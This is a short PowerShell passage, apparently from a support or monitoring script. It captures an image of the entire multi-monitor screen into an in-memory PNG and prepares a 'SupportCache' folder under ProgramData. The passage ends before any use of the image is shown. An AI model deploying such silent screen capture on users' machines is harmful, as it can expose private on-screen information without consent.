$cache = Join-Path $env:ProgramData 'SupportCache'
        Add-Type -AssemblyName System.Windows.Forms, System.Drawing
        $vs = [System.Windows.Forms.SystemInformation]::VirtualScreen
        $bmp = New-Object System.Drawing.Bitmap($vs.Width, $vs.Height)
        $gfx = [System.Drawing.Graphics]::FromImage($bmp)
        $gfx.CopyFromScreen($vs.X, $vs.Y, 0, 0, $bmp.Size)
        $ms = New-Object System.IO.MemoryStream
        $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
